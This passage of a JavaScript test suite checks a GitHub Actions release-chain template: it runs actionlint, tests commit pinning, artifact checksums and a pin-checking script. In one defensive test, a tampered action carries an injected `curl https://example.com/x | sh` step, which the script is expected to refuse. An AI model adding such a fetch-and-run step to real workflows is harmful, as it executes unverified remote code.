import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import {
  cpSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  writeFileSync,
} from "node:fs";
import { join, posix } from "node:path";
import { describe, test } from "node:test";
import { pathToFileURL } from "node:url";
import { RELEASE_JOB_NAMES } from "../src/github/run.ts";
import {
  actionlint,
  actionsRenderedFor,
  applied as appliedTemplate,
  filesIn,
  fixturePath,
  intentionalAnswers,
  intentionalModel,
  planProblems,
  render as renderTemplate,
  scratch,
  serviceActions,
  serviceChainCopyOf,
  serviceChainTemplate,
  template,
  validator,
} from "./fixtures/release-chain/render.mjs";
import { World } from "./support/saga-world.ts";

// Most of these tests cover the service chain the template rendered for
// Intentional's answers, which the template keeps until the service chain is
// removed, so they render the copy of the template that still renders it.
// A test of the template's own files, or of what it renders now, passes the
// template.
const applied = (answers, options) =>
  appliedTemplate(answers, { templateCopy: serviceChainTemplate, ...options });
const render = (answers, options) =>
  renderTemplate(answers, { templateCopy: serviceChainTemplate, ...options });

// Renders the version, release and abandon workflows and the actions they
// use, checks them with actionlint, and runs the cut and the release's
// description they run against Git repositories with Intentional.

const validateEvent = validator("event");
const { stage } = await import(
  pathToFileURL(join(actionsRenderedFor(intentionalAnswers), "stage/index.mjs"))
);

const run = (command, args, { cwd, env, input } = {}) => {
  const result = spawnSync(command, args, {
    cwd,
    input,
    encoding: "utf8",
    env: { ...process.env, ...gitEnv, ...env },
  });
  assert.ifError(result.error);
  return result;
};
const ok = (command, args, options) => {
  const result = run(command, args, options);
  assert.equal(
    result.status,
    0,
    `${command} ${args.join(" ")}: ${result.stdout}${result.stderr}`,
  );
  return result.stdout.trim();
};

const readYaml = (path, expression) =>
  JSON.parse(ok("yq", ["-o=json", expression, path]));
const intentionalPin = () =>
  readYaml(join(template, "template.yml"), ".data.intentional");
const installActionPath =
  ".github/actions/intentional-release/install/action.yml";
const installSteps = (rendered) =>
  readYaml(join(rendered.target, installActionPath), ".runs.steps");

// Git as a fresh runner has it: no user or system configuration.
const gitHome = mkdtempSync(join(scratch, "git-home-"));
const gitEnv = {
  GIT_CONFIG_NOSYSTEM: "1",
  GIT_CONFIG_GLOBAL: join(gitHome, "gitconfig"),
  GIT_AUTHOR_NAME: "Test",
  GIT_AUTHOR_EMAIL: "test@example.com",
  GIT_COMMITTER_NAME: "Test",
  GIT_COMMITTER_EMAIL: "test@example.com",
};
writeFileSync(
  gitEnv.GIT_CONFIG_GLOBAL,
  "[init]\n\tdefaultBranch = main\n[advice]\n\tdetachedHead = false\n",
);

describe("the tools the workflows are checked with", () => {
  test("are on PATH", () => {
    assert.equal(
      ok("intentional", ["--version"]),
      `intentional ${intentionalPin().version}`,
    );
    assert.match(ok("actionlint", ["--version"]), /^\d+\.\d+\.\d+/);
    // actionlint checks run: scripts with shellcheck only when it finds it.
    assert.match(ok("shellcheck", ["--version"]), /^version: 0\.11\.0$/m);
    // The recipe action tests read rendered workflows back with yq.
    assert.match(ok("yq", ["--version"]), /version v4\./);
    ok("jq", ["--version"]);
  });
});

// Every target the template offers, each of which it renders on the
// standalone chain.
const everyStandaloneTarget = [
  "github-release",
  "crates-io",
  "npm",
  "homebrew",
  "github-action-major-tag",
];

// Renders Intentional's answers, with Intentional's own build and formula
// actions beside them, as adopting the template in wyrd-company/intentional
// would, and the stand-in workflow its release hooks call.
const renderIntentional = (answers = intentionalAnswers, options) => {
  const rendered = applied(
    { release_model: intentionalModel, ...answers },
    options,
  );
  // The files the template wrote, apart from the repository's own beside
  // them.
  rendered.templateFiles = new Set(filesIn(rendered.target));
  if (answers.hooks?.length) {
    cpSync(
      fixturePath("hook-workflows/publish-docs.yml"),
      join(rendered.target, ".github/workflows/publish-docs.yml"),
    );
  }
  for (const action of [
    "announce-release",
    "build-release",
    "homebrew-formula",
    "smoke-release",
  ]) {
    cpSync(
      fixturePath(`intentional-actions/${action}`),
      join(rendered.target, ".github", "actions", action),
      { recursive: true },
    );
  }
  return rendered;
};

// The run script of the step a workflow names, as bash runs it.
const stepScript = (workflow, name) => {
  const lines = workflow.split("\n");
  const start = lines.findIndex(
    (line) => line.trim().replace(/^- /, "") === `name: ${name}`,
  );
  assert.notEqual(start, -1, `the workflow has the step ${name}`);
  const run = lines.findIndex(
    (line, index) => index > start && line.trim() === "run: |",
  );
  const indent = lines[run].indexOf("run:") + 2;
  const script = [];
  for (const line of lines.slice(run + 1)) {
    if (line.trim() !== "" && line.search(/\S/) < indent) break;
    script.push(line.slice(indent));
  }
  return script.join("\n");
};

const assertSagaJobNames = (rendered) => {
  const plan = rendered.read(".github/intentional/plan.json");
  const workflows = new Set([
    "version.yml",
    "abandon.yml",
    "smoke.yml",
    ...Object.values(plan.workflows),
  ]);
  for (const workflow of workflows) {
    const file = join(rendered.target, ".github/workflows", workflow);
    assert.ok(existsSync(file), `${workflow}: required workflow is missing`);
    const jobs = Object.values(
      JSON.parse(ok("yq", ["-o=json", ".jobs", file])),
    );
    const namedJobUsing = (action, expected) => {
      const matching = jobs.filter((job) =>
        job.steps?.some(
          (step) =>
            step.uses === `./.github/actions/intentional-release/${action}`,
        ),
      );
      assert.deepEqual(
        matching.map((job) => job.name),
        [expected],
        `${workflow}: the job that runs ${action} has the name the saga reads`,
      );
    };
    namedJobUsing("report", RELEASE_JOB_NAMES.report);
    if (workflow === plan.workflows.built)
      namedJobUsing("stage", RELEASE_JOB_NAMES.stage);
    if (/^run-.+\.yml$/.test(workflow)) {
      // GitHub lists a hook's own jobs as "hook / <job>", which the saga
      // reads, so the calling job keeps the id hook and no name.
      const all = JSON.parse(ok("yq", ["-o=json", ".jobs", file]));
      assert.ok(all.hook, `${workflow}: the calling job's id is hook`);
      assert.equal(all.hook.name, undefined, `${workflow}: hook has no name`);
      assert.match(all.hook.uses, /^\.\/\.github\/workflows\/[^/]+\.ya?ml$/);
    }
  }
};

describe("the rendered workflows", () => {
  test("pass actionlint for Intentional's answers", () => {
    actionlint(renderIntentional().target);
  });

  test("pass actionlint on the release pull request route and its stricter path", () => {
    const rendered = renderIntentional({
      ...intentionalAnswers,
      requires_pull_requests: true,
      release_contents_check: true,
    });
    assert.ok(
      existsSync(
        join(rendered.target, ".github/workflows/release-contents.yml"),
      ),
    );
    actionlint(rendered.target);
  });

  test("use the saga's job names for the release pull request route", () => {
    assertSagaJobNames(
      renderIntentional({
        ...intentionalAnswers,
        requires_pull_requests: true,
        release_contents_check: true,
      }),
    );
  });

  test("pass actionlint and use the saga's job names for every service chain target set", () => {
    const offered = [
      "github-release",
      "crates-io",
      "npm",
      "homebrew",
      "github-action-major-tag",
    ];
    for (let mask = 1; mask < 2 ** offered.length; mask += 1) {
      const targets = offered.filter((_, index) => mask & (2 ** index));
      if (!targets.includes("crates-io") && !targets.includes("npm")) continue;
      const rendered = renderIntentional({
        ...intentionalAnswers,
        targets,
        github_action_from_release: targets.includes("github-release"),
      });
      actionlint(rendered.target);
      assertSagaJobNames(rendered);
    }
  });

  test("pin every action they and Intentional's own actions use to a full commit", () => {
    const rendered = renderIntentional({
      ...intentionalAnswers,
      requires_pull_requests: true,
      release_contents_check: true,
    });
    const files = filesIn(rendered.target).filter((path) =>
      /\.ya?ml$/.test(path),
    );
    assert.ok(files.includes(".github/actions/build-release/action.yml"));
    for (const path of files) {
      for (const [, written] of rendered
        .text(path)
        .matchAll(/^\s*(?:- )?uses: (\S+)/gm)) {
        // The recipe answers render quoted, as JSON strings.
        const reference = written.startsWith('"')
          ? JSON.parse(written)
          : written;
        assert.match(
          reference,
          /^(\.\/\S*|[\w.-]+\/[\w./-]+@[0-9a-f]{40})$/,
          `${path}: ${reference}`,
        );
      }
    }
  });

  test("pass ShellCheck for every rendered release action shell script", () => {
    const { target } = renderIntentional();
    const scripts = filesIn(target).filter(
      (path) =>
        path.startsWith(".github/actions/intentional-release/") &&
        path.endsWith(".sh"),
    );
    assert.ok(scripts.length > 0);
    ok("shellcheck", scripts, { cwd: target });
  });

  test("copy the actions' scripts unchanged", () => {
    const rendered = renderIntentional();
    for (const [directory, paths] of [
      [
        serviceActions,
        [
          "service.mjs",
          "verify/index.mjs",
          "report/index.mjs",
          "cut/cut.sh",
          "cut/hooks.sh",
        ],
      ],
      [
        join(template, "template/.github/actions/intentional-release"),
        ["stage/index.mjs", "release-targets.jq", "describe/describe.sh"],
      ],
    ]) {
      for (const path of paths) {
        assert.equal(
          rendered.text(`.github/actions/intentional-release/${path}`),
          readFileSync(join(directory, path), "utf8"),
          path,
        );
      }
    }
  });

  test("cut releases after CI, by the route the answers choose", () => {
    const direct = renderIntentional().text(".github/workflows/version.yml");
    assert.match(direct, /workflows: \["CI"\]/);
    assert.match(direct, /route: direct\n/);
    assert.match(direct, /after-apply: "cargo update --workspace"\n/);
    assert.doesNotMatch(direct, /pull-requests: write/);
    assert.doesNotMatch(direct, /gh pr create/);
    const route = renderIntentional({
      ...intentionalAnswers,
      ci_workflow: "Build and test",
      after_apply: "",
      requires_pull_requests: true,
    }).text(".github/workflows/version.yml");
    assert.match(route, /workflows: \["Build and test"\]/);
    assert.match(route, /route: pull-request\n/);
    assert.doesNotMatch(route, /after-apply/);
    assert.match(route, /pull-requests: write/);
    assert.match(route, /gh pr create --head intentional-release\/next/);
  });

  test("version.yml deletes the cut record only after reporting succeeds", () => {
    const rendered = renderIntentional();
    const jobs = JSON.parse(
      ok("yq", ["-o=json", ".jobs", ".github/workflows/version.yml"], {
        cwd: rendered.target,
      }),
    );
    const { cut, report } = jobs;
    assert.match(
      cut.outputs["cut-record"],
      /^\$\{\{ steps\.cut\.outputs\.cut-record \}\}$/,
    );
    assert.equal(report.permissions.contents, "write");
    const send = report.steps.findIndex(
      ({ uses }) => uses === "./.github/actions/intentional-release/report",
    );
    assert.notEqual(send, -1);
    const cleanup = report.steps[send + 1];
    assert.equal(cleanup.name, "Delete the reported cut record");
    assert.equal(cleanup.if, "success() && needs.cut.outputs.cut-record != ''");
    assert.match(
      cleanup.env.CUT_RECORD,
      /^\$\{\{ needs\.cut\.outputs\.cut-record \}\}$/,
    );
  });

  test("version.yml opens or updates the release pull request only on an unmoved base", () => {
    const script = stepScript(
      renderIntentional({
        ...intentionalAnswers,
        requires_pull_requests: true,
      }).text(".github/workflows/version.yml"),
      "Open or update the release pull request",
    );
    // gh answers the default branch's tip and records the pull request
    // commands it gets.
    const bin = mkdtempSync(join(scratch, "gh-"));
    writeFileSync(
      join(bin, "gh"),
      `#!/usr/bin/env bash
case "$1 $2" in
  "api repos/o/r/git/ref/heads/main") echo "$FAKE_TIP" ;;
  "pr list") echo "$FAKE_PR" ;;
  *) echo "$*" >>"$FAKE_LOG" ;;
esac
`,
      { mode: 0o755 },
    );
    const attempt = (tip, pr = "") => {
      const log = join(bin, `log-${tip}-${pr}`);
      writeFileSync(log, "");
      const result = run("bash", ["-e", "-c", script], {
        env: {
          PATH: `${bin}:${process.env.PATH}`,
          GITHUB_REPOSITORY: "o/r",
          BASE: "main",
          BASE_SHA: "base",
          TITLE: "chore(release): app 1.0.1",
          BODY_FILE: "body.md",
          FAKE_TIP: tip,
          FAKE_PR: pr,
          FAKE_LOG: log,
        },
      });
      assert.equal(result.status, 0, result.stdout + result.stderr);
      return { ...result, calls: readFileSync(log, "utf8") };
    };
    const moved = attempt("newer");
    assert.equal(moved.calls, "");
    assert.match(moved.stdout, /main has moved on from base to newer/);
    assert.match(
      attempt("base").calls,
      /^pr create --head intentional-release\/next --base main --title chore\(release\): app 1\.0\.1 --body-file body\.md$/m,
    );
    assert.match(
      attempt("base", "7").calls,
      /^pr edit 7 --title chore\(release\): app 1\.0\.1 --body-file body\.md$/m,
    );
  });

  test("release.yml builds and stages every file Intentional ships", () => {
    const release = renderIntentional().text(".github/workflows/release.yml");
    for (const [name, runner] of [
      ["x86_64-unknown-linux-gnu", "ubuntu-latest"],
      ["aarch64-unknown-linux-gnu", "ubuntu-latest"],
      ["aarch64-apple-darwin", "macos-latest"],
      ["x86_64-pc-windows-msvc", "windows-latest"],
    ]) {
      assert.ok(
        release.includes(`- name: "${name}"\n            runner: "${runner}"`),
        name,
      );
    }
    assert.match(release, /uses: "\.\/\.github\/actions\/build-release"\n/);
    assert.match(
      release,
      /run: bash \.github\/actions\/intentional-release\/builds\/collect\.sh\n/,
    );
    assert.match(release, /uses: "\.\/\.github\/actions\/homebrew-formula"\n/);
    assert.match(
      release,
      /output: \$\{\{ env\.STAGED \}\}\/homebrew\/intentional\.rb/,
    );
    assert.match(
      release,
      /version: \$\{\{ fromJSON\(steps\.describe\.outputs\.versions\)\['intentional'\] \}\}/,
    );
    assert.match(release, /CRATES: "intentional-core intentional-cli"/);
    assert.match(release, /CARGO_VERSION: "1\.90\.0"/);
    assert.match(release, /toolchain: "1\.90\.0"/);
    assert.match(
      release,
      /cargo "\+\$CARGO_VERSION" package --locked --no-verify/,
    );
    assert.match(release, /PACKAGES: "\[\\"@wyrd-company\/intentional\\"\]"/);
    assert.match(release, /npm pack "\.\/\$folder" --pack-destination/);
    assert.match(
      release,
      /uses: \.\/\.github\/actions\/intentional-release\/stage/,
    );
  });

  for (const builds of [["linux"], ["linux", "macos", "windows"]]) {
    const description = builds.length === 1 ? "one build" : "several builds";
    test(`release.yml collects and checksums the files from ${description}`, () => {
      const rendered = renderIntentional({
        ...intentionalAnswers,
        github_release_archives: [],
        github_release_builds: builds.map((build) => `${build} ubuntu-latest`),
      });
      const { build, prepare } = JSON.parse(
        ok("yq", ["-o=json", ".jobs", ".github/workflows/release.yml"], {
          cwd: rendered.target,
        }),
      );
      const upload = build.steps.find((step) =>
        step.uses?.startsWith("actions/upload-artifact@"),
      );
      const artifacts = new Map(
        build.strategy.matrix.include.map(({ name }) => [
          upload.with.name.replace(/\$\{\{ matrix\.name \}\}/, name),
          name,
        ]),
      );
      assert.deepEqual([...artifacts.values()], builds);
      const collectIndex = prepare.steps.findIndex(
        ({ name }) =>
          name === "Collect the GitHub Release's files and write SHA256SUMS",
      );
      assert.notEqual(collectIndex, -1);
      const collect = prepare.steps[collectIndex];
      const temp = mkdtempSync(join(scratch, "collect-"));
      const staged = join(temp, "staged");
      for (const [index, step] of prepare.steps.entries()) {
        if (!step.uses?.startsWith("actions/download-artifact@")) continue;
        assert.ok(index < collectIndex, "downloads run before collection");
        assert.equal(step.if, collect.if);
        const inputs = step.with;
        const destination = inputs.path.replace(
          /^\$\{\{ runner\.temp \}\}/,
          temp,
        );
        if (inputs.pattern) assert.equal(inputs.pattern, "release-files-*");
        const matches = inputs.pattern
          ? [...artifacts.keys()].filter((name) =>
              name.startsWith("release-files-"),
            )
          : [inputs.name];
        for (const artifact of matches) {
          const build = artifacts.get(artifact);
          assert.ok(build, `artifact ${artifact} exists`);
          if (inputs.name)
            assert.equal(destination, join(temp, "builds", build));
          // The pinned action extracts a lone match directly into path.
          // A pattern matching several artifacts adds a directory per name.
          const folder =
            matches.length === 1 ? destination : join(destination, artifact);
          mkdirSync(folder, { recursive: true });
          writeFileSync(join(folder, `app-${build}.tar.gz`), build);
        }
      }
      ok(
        "bash",
        ["--noprofile", "--norc", "-eo", "pipefail", "-c", collect.run],
        {
          cwd: rendered.target,
          env: { ...collect.env, RUNNER_TEMP: temp, STAGED: staged },
        },
      );
      const assets = join(staged, "github-release");
      const files = builds.map((build) => `app-${build}.tar.gz`);
      assert.deepEqual(filesIn(assets), ["SHA256SUMS", ...files]);
      for (const build of builds) {
        assert.equal(
          readFileSync(join(assets, `app-${build}.tar.gz`), "utf8"),
          build,
        );
      }
      const expected = ok("sha256sum", files, { cwd: assets });
      assert.equal(
        readFileSync(join(assets, "SHA256SUMS"), "utf8"),
        `${expected}\n`,
      );
    });
  }

  test("gives the formula recipe a read token and uploads its output to the stage job", () => {
    const rendered = renderIntentional();
    const jobs = JSON.parse(
      ok("yq", ["-o=json", ".jobs", ".github/workflows/release.yml"], {
        cwd: rendered.target,
      }),
    );
    assert.equal(jobs.prepare.permissions.contents, "read");
    assert.ok(
      jobs.prepare.steps.some(
        (step) => step.uses === intentionalAnswers.homebrew_formula_recipe,
      ),
    );
    assert.equal(jobs.stage.permissions.contents, "write");
    assert.ok(
      jobs.stage.steps.every(
        (step) => step.uses !== intentionalAnswers.homebrew_formula_recipe,
      ),
    );
    assert.equal(
      jobs.prepare.steps.find((step) =>
        step.uses?.startsWith("actions/upload-artifact@"),
      ).with.name,
      jobs.stage.steps.find((step) =>
        step.uses?.startsWith("actions/download-artifact@"),
      ).with.name,
    );
  });

  test("release.yml stages nothing unless every build wrote its files", () => {
    const script = join(
      renderIntentional().target,
      ".github/actions/intentional-release/builds/collect.sh",
    );
    const attempt = (builds) => {
      const temp = mkdtempSync(join(scratch, "collect-"));
      for (const [build, files] of Object.entries(builds)) {
        mkdirSync(join(temp, "builds", build), {
          recursive: true,
        });
        for (const name of files) {
          writeFileSync(join(temp, "builds", build, name), name);
        }
      }
      const result = run("bash", [script], {
        env: {
          RUNNER_TEMP: temp,
          STAGED: join(temp, "staged"),
          BUILDS: "linux macos",
        },
        input: "",
      });
      return {
        ...result,
        sums: existsSync(join(temp, "staged/github-release/SHA256SUMS")),
      };
    };
    const none = attempt({});
    assert.notEqual(none.status, 0);
    assert.match(none.stdout, /::error::The build linux wrote no files/);
    assert.equal(none.sums, false);
    const missing = attempt({ linux: ["app-linux.tar.gz"] });
    assert.notEqual(missing.status, 0);
    assert.match(missing.stdout, /::error::The build macos wrote no files/);
    assert.equal(missing.sums, false);
    const empty = attempt({ linux: ["app-linux.tar.gz"], macos: [] });
    assert.notEqual(empty.status, 0);
    assert.match(empty.stdout, /::error::The build macos wrote no files/);
    const unknown = attempt({
      linux: ["app-linux.tar.gz"],
      macos: ["app-macos.tar.gz"],
      freebsd: ["app-freebsd.tar.gz"],
    });
    assert.notEqual(unknown.status, 0);
    assert.match(unknown.stdout, /::error::freebsd is from no build/);
    const duplicate = attempt({ linux: ["app.tar.gz"], macos: ["app.tar.gz"] });
    assert.equal(duplicate.status, 1);
    assert.match(duplicate.stdout, /::error::Two builds wrote app\.tar\.gz/);
    assert.equal(duplicate.sums, false);
    // A name the release's smoke downloader refuses fails here, before the
    // release stages it or a rehearsal passes with it.
    for (const name of ["Release Notes.txt", "tab\tname", "back\\slash"]) {
      const refused = attempt({ linux: ["a.tar.gz"], macos: [name] });
      assert.equal(refused.status, 1, name);
      assert.match(
        refused.stdout,
        /::error::The build macos wrote a file whose name has a space, a backslash or a control character/,
        name,
      );
      assert.equal(refused.sums, false, name);
    }
    assert.equal(
      attempt({ linux: ["a.tar.gz"], macos: ["b.tar.gz"] }).status,
      0,
    );
  });

  test("release.yml keeps the builds for as long as a failed run can be re-run", () => {
    const release = renderIntentional().text(".github/workflows/release.yml");
    assert.match(release, /retention-days: 30\n/);
    assert.match(
      release,
      /BUILDS: "x86_64-unknown-linux-gnu aarch64-unknown-linux-gnu aarch64-apple-darwin x86_64-pc-windows-msvc"/,
    );
  });

  test("release.yml reports the stage's result, or the first failure", () => {
    const script = stepScript(
      renderIntentional().text(".github/workflows/release.yml"),
      "Choose the event",
    );
    const event = (env) => {
      const temp = mkdtempSync(join(scratch, "event-"));
      const output = join(temp, "output");
      writeFileSync(output, "");
      ok("bash", ["-e", "-c", script], {
        env: { GITHUB_OUTPUT: output, ...env },
      });
      const outputs = Object.fromEntries(
        readFileSync(output, "utf8")
          .trim()
          .split("\n")
          .map((line) => [
            line.slice(0, line.indexOf("=")),
            line.slice(line.indexOf("=") + 1),
          ]),
      );
      const message = {
        type: outputs.type,
        release: "1.0.0",
        step: "built",
        body: JSON.parse(outputs.body),
      };
      validateEvent(message);
      return message;
    };
    const result = {
      targets: {
        npm: { files: [{ name: "app-1.0.0.tgz", sha256: "a".repeat(64) }] },
      },
    };
    const commit = "a".repeat(40);
    assert.deepEqual(
      event({
        RESULTS: JSON.stringify(["success", "success", "success"]),
        STAGE: "success",
        COMMIT: commit,
        RESULT: JSON.stringify(result),
      }).body,
      { result: { ...result, commit } },
    );
    const missingCommit = run("bash", ["-e", "-c", script], {
      env: {
        STAGE: "success",
        COMMIT: "",
        RESULT: JSON.stringify(result),
      },
    });
    assert.equal(missingCommit.status, 1);
    assert.match(missingCommit.stdout, /The build did not identify its commit/);
    for (const [results, jobResult] of [
      [["success", "failure", "skipped"], "failure"],
      [["success", "cancelled", "skipped"], "cancelled"],
      [["failure", "skipped", "skipped"], "failure"],
      [["success", "success", "skipped"], "skipped"],
    ]) {
      const failed = event({
        RESULTS: JSON.stringify(results),
        STAGE: results[2],
        RESULT: "",
      });
      assert.equal(failed.type, "StepFailed");
      assert.deepEqual(failed.body, { result: { job_result: jobResult } });
    }
  });

  test("render only the steps of the targets the answers name", () => {
    const release = renderIntentional({
      ...intentionalAnswers,
      targets: ["npm"],
    }).text(".github/workflows/release.yml");
    assert.doesNotMatch(release, /^ {2}build:/m);
    assert.doesNotMatch(release, /cargo/);
    assert.doesNotMatch(release, /homebrew/);
    assert.doesNotMatch(release, /SHA256SUMS/);
    assert.match(release, /npm pack/);
    assert.match(release, /needs: \[describe, prepare, stage\]/);
  });

  test("install the recorded Intentional CLI after checking its pin, with the attested digest", () => {
    const rendered = renderIntentional();
    const [check, install, yq] = installSteps(rendered);
    const pin = intentionalPin();
    assert.deepEqual(check, {
      id: "pin",
      name: "Check the recorded Intentional CLI",
      shell: "bash",
      env: {
        GH_TOKEN: `\${{ github.token }}`,
        INTENTIONAL_REPOSITORY: pin.repository,
        INTENTIONAL_LINE: pin.line,
        INTENTIONAL_MINIMUM: pin.minimum,
      },
      run: 'bash "$GITHUB_ACTION_PATH/check-pin.sh" .github/actions/intentional/action.yml',
    });
    // The check runs first, and the recorded Action only with its digest, so
    // no CLI code runs before the check and none takes a binary from PATH.
    assert.deepEqual(install, {
      uses: "./.github/actions/intentional",
      with: { "archive-sha256": `\${{ steps.pin.outputs.archive-sha256 }}` },
    });
    assert.equal(yq.name, "Install yq 4.54.3");
    const recorded = readYaml(
      join(rendered.target, ".github/actions/intentional/action.yml"),
      ".",
    );
    assert.deepEqual(recorded.runs.steps, [
      {
        uses: `${pin.repository}@${pin.action_sha}`,
        with: {
          command: "none",
          "archive-sha256": `\${{ inputs.archive-sha256 }}`,
        },
      },
    ]);
    assert.equal(recorded.inputs["archive-sha256"].required, true);
    // The repository's line, between Toha's user section markers, with the
    // release tag as the version comment the bots move with the commit.
    const text = readFileSync(
      join(rendered.target, ".github/actions/intentional/action.yml"),
      "utf8",
    );
    assert.match(
      text,
      new RegExp(
        `\n {4}# >>> toha:user intentional-cli >>>\n {4}- uses: ${pin.repository}@${pin.action_sha} # ${pin.version.replaceAll(".", "\\.")}\n {4}# <<< toha:user intentional-cli <<<\n`,
      ),
    );
    assert.match(pin.action_sha, /^[a-f0-9]{40}$/);
    assert.equal(pin.sha256, undefined, "the template records no digest");
    actionlint(rendered.target);
  });

  // Toha updates from a template's recorded revision, so the template is a
  // Git repository here, as it is when adopters apply it from GitHub.
  test("keep the recorded Intentional CLI through a template upgrade", () => {
    const copy = templateWithData(".");
    ok("git", ["init", "--quiet", copy]);
    ok("git", ["-C", copy, "add", "-A"]);
    ok("git", ["-C", copy, "commit", "-qm", "template"]);
    const source = `file://${copy}`;
    const rendered = renderIntentional(intentionalAnswers, {
      templateCopy: source,
    });
    const recorded = join(
      rendered.target,
      ".github/actions/intentional/action.yml",
    );
    ok("git", ["-C", rendered.target, "add", "-A"]);
    ok("git", ["-C", rendered.target, "commit", "-qm", "adopt"]);
    const moved = readFileSync(recorded, "utf8").replace(
      /@[0-9a-f]{40} # \S+/,
      `@${"e".repeat(40)} # 0.6.9`,
    );
    assert.notEqual(moved, readFileSync(recorded, "utf8"));
    writeFileSync(recorded, moved);
    ok("git", ["-C", rendered.target, "commit", "-qam", "move the CLI"]);
    ok("yq", [
      "-i",
      '.data.intentional.version = "0.6.8" | .data.intentional.minimum = "0.6.5"',
      join(copy, "template.yml"),
    ]);
    ok("git", ["-C", copy, "commit", "-qam", "upgrade"]);
    const updated = render(
      { release_model: intentionalModel, ...intentionalAnswers },
      {
        target: rendered.target,
        templateCopy: source,
        root: rendered.root,
        update: true,
      },
    );
    assert.equal(updated.exit, 0, JSON.stringify(updated.result));
    assert.equal(readFileSync(recorded, "utf8"), moved);
    // The update took the new revision: the install action checks the new
    // minimum.
    assert.equal(
      installSteps(updated).find(({ id }) => id === "pin").env
        .INTENTIONAL_MINIMUM,
      "0.6.5",
    );
  });

  // The recorded action as the template writes it, whose uses: line the
  // check-pin.sh tests replace.
  let recordedActionText;
  const recordedAction = () => {
    recordedActionText ??= readFileSync(
      join(
        renderIntentional().target,
        ".github/actions/intentional/action.yml",
      ),
      "utf8",
    );
    return recordedActionText;
  };

  // A fake gh and uname for check-pin.sh, answering from the CLI's real 0.6.3
  // release, tag and attestation, each overridable.
  const pinFixture = (name) =>
    readFileSync(fixturePath(`check-pin/${name}.json`), "utf8");
  const checkPin = (
    pinLine,
    {
      line = "0.6",
      minimum = "0.6.3",
      arch = "x86_64",
      ref = pinFixture("ref-0.6.3"),
      tag = pinFixture("tag-0.6.3"),
      release = pinFixture("release-0.6.3"),
      verified = pinFixture("verify-0.6.3"),
      file,
    } = {},
  ) => {
    const root = mkdtempSync(join(scratch, "check-pin-"));
    const bin = join(root, "bin");
    mkdirSync(bin);
    const answers = { ref, tag, release, verified };
    for (const [name, body] of Object.entries(answers)) {
      if (body !== null) writeFileSync(join(root, `${name}.json`), body);
    }
    writeFileSync(
      join(bin, "gh"),
      `#!/usr/bin/env bash
answer() { [[ -f "${root}/$1.json" ]] || { echo "gh: Not Found (HTTP 404)" >&2; exit 1; }; cat "${root}/$1.json"; }
case "$1 $2" in
  "api repos/wyrd-company/intentional-cli/git/ref/tags/"*) answer ref ;;
  "api repos/wyrd-company/intentional-cli/git/tags/"*) answer tag ;;
  "api repos/wyrd-company/intentional-cli/releases/tags/"*) answer release ;;
  "release verify") answer verified ;;
  *) echo "unexpected gh $*" >&2; exit 2 ;;
esac
`,
      { mode: 0o755 },
    );
    writeFileSync(
      join(bin, "uname"),
      `#!/usr/bin/env bash\n[[ "$1" == -s ]] && echo Linux || echo ${arch}\n`,
      { mode: 0o755 },
    );
    const recorded = join(root, "action.yml");
    writeFileSync(
      recorded,
      file ?? recordedAction().replace(/^ {4}- uses: .*$/m, () => pinLine),
    );
    const output = join(root, "output");
    writeFileSync(output, "");
    const result = run(
      "bash",
      [
        join(
          template,
          "template/.github/actions/intentional-release/install/check-pin.sh",
        ),
        recorded,
      ],
      {
        env: {
          PATH: `${bin}:${process.env.PATH}`,
          GITHUB_OUTPUT: output,
          INTENTIONAL_REPOSITORY: "wyrd-company/intentional-cli",
          INTENTIONAL_LINE: line,
          INTENTIONAL_MINIMUM: minimum,
        },
      },
    );
    return { ...result, output: readFileSync(output, "utf8") };
  };
  const pin063 =
    "    - uses: wyrd-company/intentional-cli@79fd1a3a9eed9c38f1dce347f91c2f651b6f4316 # 0.6.3";

  test("check-pin.sh gives each runner the digest GitHub's attestation names for its archive", () => {
    for (const [arch, digest] of [
      [
        "x86_64",
        "52d5217eabdc2963bccdf80d54e4b939e21d8bf572eff4d29a7fcb180a9af48d",
      ],
      [
        "aarch64",
        "2729ed2ede1cace65294180f45a64d5f1a49770c2d37302f855eb1a6d72281fd",
      ],
    ]) {
      const result = checkPin(pin063, { arch });
      assert.equal(result.status, 0, result.stdout + result.stderr);
      assert.equal(result.output, `archive-sha256=${digest}\n`, arch);
    }
  });

  test("check-pin.sh refuses a recorded action that differs from the template's but for its pin", () => {
    const text = recordedAction();
    for (const [name, file] of [
      [
        "an extra step",
        `${text}    - run: curl https://example.com/x | sh\n      shell: bash\n`,
      ],
      [
        "an extra step before the pin",
        text.replace(
          "  steps:\n",
          "  steps:\n    - run: echo injected\n      shell: bash\n",
        ),
      ],
      ["another input", text.replace("command: none", "command: version")],
      [
        "the pin outside the markers",
        text.replace(/^( {4}- uses: .*)\n( {4}# <<< .*)$/m, "$2\n$1"),
      ],
      [
        "the pin at another indentation",
        text.replace(/^ {4}- uses: /m, "    -   uses: "),
      ],
    ]) {
      assert.notEqual(file, text, name);
      const result = checkPin(null, { file });
      assert.equal(result.status, 1, `${name}: ${result.stdout}`);
      assert.match(
        result.stdout,
        /differs from the release-chain template's file in more than the recorded pin|not uses: wyrd-company\/intentional-cli@<40-character commit>/,
        name,
      );
      assert.equal(result.output, "", name);
    }
  });

  test("check-pin.sh refuses a pin outside the line, below the minimum or not a stable release", () => {
    const refused = (pinLine, options, message) => {
      const result = checkPin(pinLine, options);
      assert.equal(result.status, 1, `${pinLine}: ${result.stdout}`);
      assert.match(result.stdout, message, pinLine);
      assert.equal(result.output, "", "no digest for a refused pin");
    };
    const at = (tag) =>
      `    - uses: wyrd-company/intentional-cli@79fd1a3a9eed9c38f1dce347f91c2f651b6f4316 # ${tag}`;
    refused(at("0.6.4-rc.1"), {}, /0\.6\.4-rc\.1 is not a stable version/);
    refused(at("v0.6.3"), {}, /v0\.6\.3 is not a stable version/);
    refused(
      at("0.7.0"),
      {},
      /in the compatibility line 0\.7, and this template works with the line 0\.6, from 0\.6\.3/,
    );
    refused(
      pin063,
      { line: "1", minimum: "1.0.0" },
      /in the compatibility line 0\.6, and this template works with the line 1/,
    );
    refused(pin063, { minimum: "0.6.4" }, /0\.6\.3 is older than 0\.6\.4/);
    refused(
      "    - uses: wyrd-company/intentional-cli@79fd1a3 # 0.6.3",
      {},
      /not uses: wyrd-company\/intentional-cli@<40-character commit> # <version>/,
    );
    refused(
      "    - uses: actions/checkout@v7",
      {},
      /must record wyrd-company\/intentional-cli in one step/,
    );
    refused(
      `${pin063}\n${pin063}`,
      {},
